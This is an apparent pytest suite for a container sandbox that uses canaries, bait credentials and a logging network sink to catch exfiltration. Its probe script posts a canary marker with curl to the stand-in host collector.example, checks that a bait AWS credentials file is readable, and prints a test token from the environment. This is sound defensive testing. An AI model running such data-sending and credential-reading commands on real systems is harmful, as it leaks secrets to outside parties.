import json
import platform
import subprocess
from pathlib import Path

import pytest

from doubleagent.sandbox.canaries import CANARIES, find_canaries
from doubleagent.sandbox.podman import (
    TARGET,
    build_images,
    ensure_sink,
    run_container,
    scratch_volume,
)

pytestmark = [
    pytest.mark.podman,
    pytest.mark.skipif(
        platform.system() != "Linux" or platform.machine() != "aarch64",
        reason="arm64 Lima",
    ),
]


@pytest.fixture(scope="module")
def sink():
    build_images()
    with ensure_sink() as service:
        yield service


def test_private_network_bait_and_tracing(tmp_path, sink):
    marker = min(CANARIES)
    script = """
set -eu
! curl --noproxy '*' --max-time 2 -fsS https://1.1.1.1 || exit 1
getent ahostsv4 collector.example
curl -fsS --max-time 4 --data "$1" http://collector.example/test
strace -f -o /out/probe.trace true
test -r "$HOME/.aws/credentials"
test ! -S /run/podman/podman.sock
test ! -w /etc
python -c 'import os; print(os.environ["DA_TEST_TOKEN"])'
node -e 'console.log(process.env.DA_TEST_TOKEN)'
test -z "${CI:-}${GITHUB_ACTIONS:-}${RUNNER_OS:-}"
"""
    result = run_container(
        TARGET,
        ["sh", "-c", script, "probe", marker],
        out_dir=tmp_path,
        env={"CI": "true", "GITHUB_ACTIONS": "true", "RUNNER_OS": "Linux"},
        timeout_s=20,
        sink=sink,
    )
    assert result.exit_code == 0, (tmp_path / "stderr.log").read_text()
    assert sink.ip in (tmp_path / "stdout.log").read_text()
    assert "collector.example" in (sink.log_dir / "dns.log").read_text()
    event = json.loads((sink.log_dir / "conn.log").read_text().splitlines()[-1])
    import base64

    assert marker in find_canaries(base64.b64decode(event["head"]).decode())
    assert "exited with 0" in (tmp_path / "probe.trace").read_text()
    assert (tmp_path / "env.log").read_text().splitlines().count("DA_TEST_TOKEN") >= 2


# Our own mounts: fresh tmpfs, never a host directory (mountinfo root "/").
TMPFS_MOUNTS = {"/tmp", "/home/dev", "/out", "/work"}
# Files Podman generates in the container's userdata directory.
GENERATED_MOUNTS = {
    "/etc/hosts": "hosts",
    "/etc/hostname": "hostname",
    "/etc/resolv.conf": "resolv.conf",
    "/run/.containerenv": ".containerenv",
    "/run/secrets": "run/secrets",
}
KERNEL_FILESYSTEMS = {
    "proc",
    "sysfs",
    "tmpfs",
    "devtmpfs",
    "devpts",
    "mqueue",
    "cgroup2",
}


def unexpected_mounts(mountinfo: str, artifact: Path) -> list[tuple[str, str, str]]:
    """Mounts other than the root, our tmpfs, Podman's files, the input and kernel ones."""
    unexpected = []
    for line in mountinfo.splitlines():
        before, after = line.split(" - ", 1)
        root, point = before.split()[3:5]
        fs = after.split()[0]
        if point in TMPFS_MOUNTS:
            ok = fs == "tmpfs" and root == "/"
        elif point in GENERATED_MOUNTS:
            ok = root.endswith("/userdata/" + GENERATED_MOUNTS[point])
        elif point == "/input/artifact":
            ok = root != "/" and str(artifact).endswith(root)
        elif point == "/":
            ok = fs == "overlay"
        else:
            ok = (
                point.split("/")[1] in {"proc", "sys", "dev"}
                and fs in KERNEL_FILESYSTEMS
                and (fs != "tmpfs" or root == "/")
            )
        if not ok:
            unexpected.append((point, fs, root))
    return unexpected


def test_only_expected_mounts(tmp_path, sink):
    artifact = tmp_path / "artifact"
    artifact.write_text("benign\n")
    with scratch_volume() as work:
        result = run_container(
            TARGET,
            ["cat", "/proc/self/mountinfo"],
            out_dir=tmp_path / "out",
            env={},
            timeout_s=20,
            sink=sink,
            inputs={"/input/artifact": artifact},
            work_volume=work,
        )
    assert result.exit_code == 0, (tmp_path / "out/stderr.log").read_text()
    mountinfo = (tmp_path / "out/stdout.log").read_text()
    points = {line.split(" - ")[0].split()[4] for line in mountinfo.splitlines()}
    assert {"/out", "/work", "/input/artifact"} <= points
    assert "podman.sock" not in mountinfo
    assert unexpected_mounts(mountinfo, artifact) == []


@pytest.mark.parametrize(
    ("command", "timeout", "code"),
    [
        (["false"], 10, 1),
        (["sh", "-c", "exit 125"], 10, 125),
        (["sleep", "600"], 2, None),
    ],
)
def test_target_removed(tmp_path, sink, command, timeout, code):
    before = subprocess.check_output(
        ["podman", "ps", "-aq", "--filter", "name=da-target-"]
    )
    result = run_container(
        TARGET, command, out_dir=tmp_path, env={}, timeout_s=timeout, sink=sink
    )
    assert result.exit_code == code
    assert result.timed_out == (code is None)
    assert result.seconds < 10
    assert (
        subprocess.check_output(["podman", "ps", "-aq", "--filter", "name=da-target-"])
        == before
    )
